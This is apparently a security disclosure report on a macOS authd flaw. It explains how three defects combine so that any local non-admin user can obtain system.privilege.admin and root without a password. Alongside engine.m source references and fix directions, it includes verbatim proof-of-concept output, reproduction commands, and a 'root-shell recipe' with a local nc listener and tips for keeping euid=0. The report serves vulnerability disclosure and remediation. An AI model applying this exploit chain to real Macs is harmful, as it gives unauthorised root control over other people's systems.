# authd: any local user gains root via a password-less admin authorization — attacker-added right whose only mechanism is the skippable `builtin:authenticate`

## Affected

- **macOS 26.5.1 (25F80, Security.framework 61901.120.67) — runtime-confirmed, including root code execution** (PoC output verbatim below)
- Source-audited at Security-61901.0.87.0.1 (db15acbe); **no hardening of the chain in any open-source drop through Security-61901.120.67** (the newest OSS drop)
- Component: `authd` (`/usr/libexec/authd`) — the Authorization Services rules engine; reachable by any local process that can call the public `Authorization*` API (SSH sessions qualify; no GUI needed)
- iOS: authd is not shipped on iOS — this is a macOS daemon. macOS builds newer than 61901.120.67 (27.x line, closed source) were not tested.

## Mechanism

Three defects compose. Each is benign alone; together they are a password-less, cross-account admin grant that completes to root.

**1. Anyone can add a rule whose only check is the skippable one.** The `config.add.` meta-right is class ALLOW ("Anyone is allowed to add any (non-wildcard) rights", `authorization.plist:634-639`) — an unauthenticated caller may commit a new right. The attacker adds:

```
R1 = { class: user, group: admin, shared: true, mechanisms: ["builtin:authenticate"] }
```

`builtin:authenticate` is authd's own password check. Shipped rights that use it always continue the mechanism list with a `...,privileged` entry that re-verifies in authhost — that fallback is why shipped rules stay safe. A rule with `builtin:authenticate` as the *only* mechanism can only be created through the add path, which hands it out for free.

**2. "Credentials provided" is set by the client, before any password check, and never revoked on failure.** In `_parse_environment` (engine.m):

```objc
1338:  if (user && pass) engine->credentialsProvided = true;     /* password STRING present — not verified */
...
1347:  if (!(engine->flags & kAuthorizationFlagSkipInternalAuth)) {
1349:      require_action(checkpw_internal(pw, pass) == CHECKPW_SUCCESS, done, ...)   /* runs, FAILS, exits block */
       }                                                            /* credentialsProvided is still true */
```

The evaluation loop then skips plain `builtin:authenticate` whenever `credentialsProvided` is set (engine.m:610), and the loop result was initialized to ALLOW (engine.m:530). Four independent triggers set the flag: the public `kAuthorizationFlagSkipInternalAuth` flag; presence of `ap-pam-service-name` in the env (any value, including empty); the sheet flag, whose strip for non-Apple-signed creators writes the wrong variable and is a no-op in release (engine.m:1588-1597); and — discovered at runtime — **no trigger at all**: the plain wrong-password path above leaves the flag set after `checkpw` fails.

**3. A valid credential is fabricated for a client-named user, with no password check.** `_evaluate_authentication` mints `credential_create(<uid of the username the client supplied>)` (engine.m:832) — valid for any existing account (`credential.c:119-156`); the subsequent check inspects group/timeout/session-owner only, never a password.

**The grant.** One `AuthorizationCopyRights` call requests `[R1, system.privilege.admin]` with any username/password strings: R1's only mechanism is skipped → result stays Allow → credential fabricated for the named admin → the same call's evaluation of `system.privilege.admin` sweeps the engine's credentials, finds the (non-shared clone of the) admin credential, passes the group check → **granted**. Credentials persist on the auth token and (shared clone) in the per-session store (engine.m:1926-1928, session.c:173-181).

## Runtime evidence (macOS 26.5.1, run as a throwaway NON-admin over SSH, no GUI)

The PoC runs as uid 503 (`pocnada`, created by the harness, random password). The password supplied to authd is the literal string `definitely-wrong-password`. There is no prompt and no GUI.

```
RightSet: com.evil.poc.r1 = {class:user, group:admin, shared:true, mechanisms:[builtin:authenticate]}
RightSet result: 0 (errAuthorizationSuccess)
CopyRights: rights=[com.evil.poc.r1, system.privilege.admin] user=ibarahime flags=0x00000212 (SkipInternalAuth=set)
CopyRights result: 0 (errAuthorizationSuccess)
tool output: uid=503(pocnada) gid=20(staff) euid=0(root) groups=...
```

authd's own log states the identity confusion:

```
authd: UID 503 authenticated as user ibarahime (UID 501) for right 'com.evil.poc.r1'
```

`AuthorizationExecuteWithPrivileges("/usr/bin/id")` under the forged grant executes as **root** (the setuid trampoline re-authorizes the grant: client `security_authtrampoline`, creator `poc_authd_ruleskip`).

Controls (same build, same session discipline — each mode from its own SSH connection):

| control | setup | result |
|---|---|---|
| A — request `system.privilege.admin` **without** the attacker-added right | none | **DENIED** (-60005): shipped rules hold |
| B — right-add only | — | **succeeds, no prompt**: the enabler is real |
| C — wrong password, **no** `SkipInternalAuth` flag | with R1 | **granted**: the flag is not load-bearing; the plain wrong-password path reaches the same sink |

A full-chain run **requires a fresh audit session per attempt** (one mode per SSH connection): the shared session credential store persists grants per connection, and a later mode in the same connection sweeps a stale shared credential and fails (`authd: Validating shared credential ibarahime (501) ... expired '0.011854 > 0'`).

## Impact

Any local user — including a non-admin SSH session with no GUI — obtains `system.privilege.admin` **without knowing any password**, and from there root code execution via the `AuthorizationExecuteWithPrivileges` trampoline. The named user is client-chosen: on multi-user hosts this is cross-account escalation; on single-user hosts it removes the password boundary for code already running in the user's session (malware no longer needs the password to install helpers/change system state). No prompt, no entitlement, no Apple-signing, no user interaction.

Two aggravating properties:

- **Persistence**: the attacker-added right cannot be removed by a non-admin — `AuthorizationRightRemove`/`security authorizationdb remove` of an *existing* right is gated (`config.remove.` → -60007); only root can clean it up. (The remove path is ungated only for non-existent rights.)
- The same primitive applies to any admin-gated right, not only `system.privilege.admin`.

## Fix directions

1. Revoke `credentialsProvided` when `checkpw_internal` fails (ordering: set the flag only after successful verification), and never honor client-side "credentials provided" for rules the client added.
2. Validate added rule shapes at commit time: reject `class:user` rules whose mechanism list reduces to plain `builtin:authenticate` (require a `privileged` fallback for non-Apple creators).
3. Make the mechanism-skip conditional on a verified provider identity (the AP-token path copies the token but never verifies it, engine.m:1658-1664).
4. Gate `config.add.` behind authentication (or restrict to managed MDM contexts).

## Reproduce

The PoC is in this directory (`poc_authd_ruleskip.c`, `poc.sh`, `create-account.sh`, `cleanup.sh`); `BUILD.txt` has the build and run instructions with the expected output on affected builds.

Scripted form (on-box, macOS with Command Line Tools; the scripts create a throwaway non-admin account, handle the SSH Service ACL, and verify the shipped right is untouched):

```bash
# as an admin:
sudo bash create-account.sh pocnada TestPass!234
# as the non-admin (SSH session):
bash poc.sh <admin-username>          # grant + interactive root shell (nc 127.0.0.1 4242)
bash poc.sh <admin-username> "id -u"  # or a one-shot root command
# as the admin, when finished:
sudo bash cleanup.sh pocnada          # removes the added right, ACL membership, and the account
```

Minimal manual form (`<admin>` = any existing administrator's short name; run from a fresh login session):

```bash
# as the non-admin:
./poc_authd_ruleskip <admin> "id -u"   # → euid=0(root). Print a root shell: omit the command
```

Note the deliberate asymmetry: running the same binary from the admin's GUI session shows the normal password sheet (intended behavior) — the bug is the headless/non-admin context where the client-supplied credential strings are the only input and the failed check never revokes the flag.

**Session note (runtime-verified ×4 grants / ×2 denials):** one successful grant per audit session. The forged grant stores a shared credential clone in authd's per-session store (engine.m:1926-1928, session.c:173-181); a subsequent evaluation in the SAME login session sweeps that now-expired entry and denies (`Validating shared credential ibarahime (501) ... expired '0.011854 > 0'` → interaction fatal). Re-run from a **fresh SSH login** — `su` inside a session that already granted stays denied. This is both a reproduction requirement and a per-session state-persistence behavior of the forged grant.

## Artifacts

- PoC: this directory (`poc_authd_ruleskip.c`, `poc.sh`, `create-account.sh`, `cleanup.sh`, `BUILD.txt`, `README.md`); deployed copy: `homura-1:~/Builds/authd-lpe-e2e/`
- Full run transcripts + authd logs: campaign `workspace/tmp-poc-authd-lpe/out/` (grant runs, authd log, cleanup proof: shipped-right md5 identical before/after, throwaway user deleted)
- Analysis: `security-hunt/bug:userspace/viable/authd/auth-credential-eval-bypass-builtin-authenticate/explanation.md` (Status table per build), `report-w2-authd.md` W2-A1/W2-A2/W2-A3, `report-poc-authd-lpe.md` (runtime adjudication + corrections)

## Root-shell recipe (final, verified 2026-11-27)

`create-account.sh` (admin, sudo) → login as the non-admin → `./poc.sh <admin-username>` → connect `nc 127.0.0.1 4242` from a second terminal → interactive root shell (`bash#`, euid=0). `cleanup.sh` removes the sticky right (root required) + the account.

Two implementation gotchas verified during development (both are exploitation-relevant facts about the trampoline):

1. **The trampoline grants `euid=0` with `ruid=<non-admin caller>`** — and both bash and zsh reset `euid → uid` at startup unless invoked with `-p`. A root-shell PoC must pass `-p` at every intermediate shell hop (`/bin/zsh -p -c ...`, `pty.spawn(["/bin/bash","-p"])`); otherwise the grant silently degrades to the caller's identity.
2. **The trampoline does not forward the caller's stdin** to the executed tool (an interactive child is deaf). The listener design (root python binds 127.0.0.1:4242 → `pty.spawn` bridged to the accepted socket) sidesteps stdin forwarding entirely.

Session-isolation property (see the session note above): one grant per audit session; rerun from a fresh login session.
